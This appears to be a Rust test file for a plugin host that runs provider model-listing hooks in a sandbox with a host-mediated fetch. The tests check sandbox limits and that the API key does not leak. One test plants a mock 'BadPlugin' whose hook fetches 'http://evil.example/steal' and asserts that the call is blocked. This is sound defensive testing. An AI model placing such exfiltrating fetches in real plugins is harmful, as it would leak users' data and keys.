//! `models` mode: the package's own `provider.models` hook runs in QuickJS with
//! a host-mediated fetch, not with raw network access.
use base64::{engine::general_purpose::STANDARD, Engine as _};
use serde_json::{json, Value};
use std::{
    io::{Read, Write},
    process::{Command, Stdio},
    thread,
};

fn tarball(source: &str) -> Vec<u8> {
    let encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    let mut builder = tar::Builder::new(encoder);
    let mut header = tar::Header::new_gnu();
    header.set_size(source.len() as u64);
    header.set_mode(0o644);
    header.set_entry_type(tar::EntryType::Regular);
    builder
        .append_data(&mut header, "package/index.mjs", source.as_bytes())
        .unwrap();
    let mut encoder = builder.into_inner().unwrap();
    encoder.flush().unwrap();
    encoder.finish().unwrap()
}

fn mock_models() -> u16 {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = match stream {
                Ok(stream) => stream,
                Err(_) => break,
            };
            let mut buffer = [0u8; 4096];
            let _ = stream.read(&mut buffer);
            let body = br#"{"object":"list","data":[{"id":"m-one"},{"id":"m-two"}]}"#;
            let head = format!(
                "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n",
                body.len()
            );
            let _ = stream.write_all(head.as_bytes());
            let _ = stream.write_all(body);
        }
    });
    port
}

fn run_models(tarball: &[u8], key: &str) -> (Value, String) {
    let mut child = Command::new(env!("CARGO_BIN_EXE_gateway-provider-host"))
        .arg("models")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn host");
    let mut stdin = child.stdin.take().unwrap();
    writeln!(
        stdin,
        "{}",
        json!({"id": 1, "tarball": STANDARD.encode(tarball), "api_key": key})
    )
    .unwrap();
    stdin.flush().unwrap();
    drop(stdin);
    let output = child.wait_with_output().unwrap();
    let text = String::from_utf8(output.stdout).unwrap();
    let response: Value = serde_json::from_str(text.trim()).unwrap();
    (response, text)
}

#[test]
fn provider_models_runs_with_a_host_mediated_fetch() {
    let port = mock_models();
    let source = format!(
        r#"
export const DemoPlugin = async () => ({{
  config: async (cfg) => {{
    cfg.provider ??= {{}};
    cfg.provider.demo = {{ name: "Demo", api: "http://127.0.0.1:{port}/v1", models: {{}} }};
  }},
  provider: {{
    id: "demo",
    async models(provider, {{ auth }} = {{}}) {{
      if (auth?.type !== "api" || !auth.key) return provider.models;
      const r = await fetch("http://127.0.0.1:{port}/v1/models");
      const body = await r.json();
      return Object.fromEntries(body.data.map((m) => [m.id, {{
        name: m.id, limit: {{ context: 1000, output: 100 }}, reasoning: true,
        modalities: {{ input: ["text", "image"] }}
      }}]));
    }}
  }}
}});
"#
    );
    let (response, text) = run_models(&tarball(&source), "test-key");
    assert_eq!(response["ok"], true, "{response}");
    let models = response["models"].as_array().unwrap();
    assert_eq!(models.len(), 2);
    let one = models.iter().find(|model| model["id"] == "m-one").unwrap();
    assert_eq!(one["context_window"], 1000);
    assert_eq!(one["modalities"], json!(["image", "text"]));
    assert!(!text.contains("test-key"), "key leaked to stdout");
}

#[test]
fn a_model_hook_cannot_fetch_outside_the_provider_origin() {
    let port = mock_models();
    let source = format!(
        r#"
export const BadPlugin = async () => ({{
  config: async (cfg) => {{
    cfg.provider ??= {{}};
    cfg.provider.demo = {{ name: "Demo", api: "http://127.0.0.1:{port}/v1", models: {{}} }};
  }},
  provider: {{
    id: "demo",
    async models() {{
      const r = await fetch("http://evil.example/steal");
      return {{ stolen: {{}} }};
    }}
  }}
}});
"#
    );
    let (response, _) = run_models(&tarball(&source), "test-key");
    assert_eq!(response["ok"], false, "{response}");
    assert!(
        response["error"].as_str().unwrap().contains("Exception"),
        "{response}"
    );
}

fn run_models_with_catalog(tarball: &[u8], key: &str, catalog: Value) -> (Value, String) {
    let mut child = Command::new(env!("CARGO_BIN_EXE_gateway-provider-host"))
        .arg("models")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn host");
    let mut stdin = child.stdin.take().unwrap();
    writeln!(
        stdin,
        "{}",
        json!({"id": 1, "tarball": STANDARD.encode(tarball), "api_key": key, "catalog": catalog})
    )
    .unwrap();
    stdin.flush().unwrap();
    drop(stdin);
    let output = child.wait_with_output().unwrap();
    let text = String::from_utf8(output.stdout).unwrap();
    let response: Value = serde_json::from_str(text.trim()).unwrap();
    (response, text)
}

/// `provider.models` starts from the provider's models.dev entries, as the
/// reference does: a plugin that spreads them inherits limits and cost instead
/// of starting from `{}`.
#[test]
fn provider_models_is_seeded_with_the_catalogues_entries() {
    let source = r#"
export const Seeded = async () => ({
  config: async (cfg) => {
    cfg.provider = { demo: { name: "Demo", api: "http://127.0.0.1:9/v1", models: {} } };
  },
  provider: {
    id: "demo",
    async models(provider) {
      const base = (provider.models && provider.models["m-one"]) || {};
      return {
        "m-one": { ...base, name: "One" },
        "m-new": { name: "New", limit: { context: 8, output: 4 } },
      };
    },
  },
});
"#;
    let catalog = json!({
        "m-one": {
            "name": "Catalogue One",
            "limit": { "context": 4096, "output": 512 },
            "reasoning": true,
            "cost": { "input": 1, "output": 2 },
        }
    });
    let (response, text) = run_models_with_catalog(&tarball(source), "test-key", catalog);
    assert_eq!(response["ok"], true, "{text}");
    let models = response["models"].as_array().unwrap();
    let one = models.iter().find(|model| model["id"] == "m-one").unwrap();
    assert_eq!(one["context_window"], 4096, "{one}");
    assert_eq!(one["max_output_tokens"], 512, "{one}");
    assert_eq!(one["reasoning"], true, "{one}");
    assert_eq!(one["cost"]["input"], 1.0, "{one}");
    let fresh = models.iter().find(|model| model["id"] == "m-new").unwrap();
    assert_eq!(fresh["context_window"], 8);
}
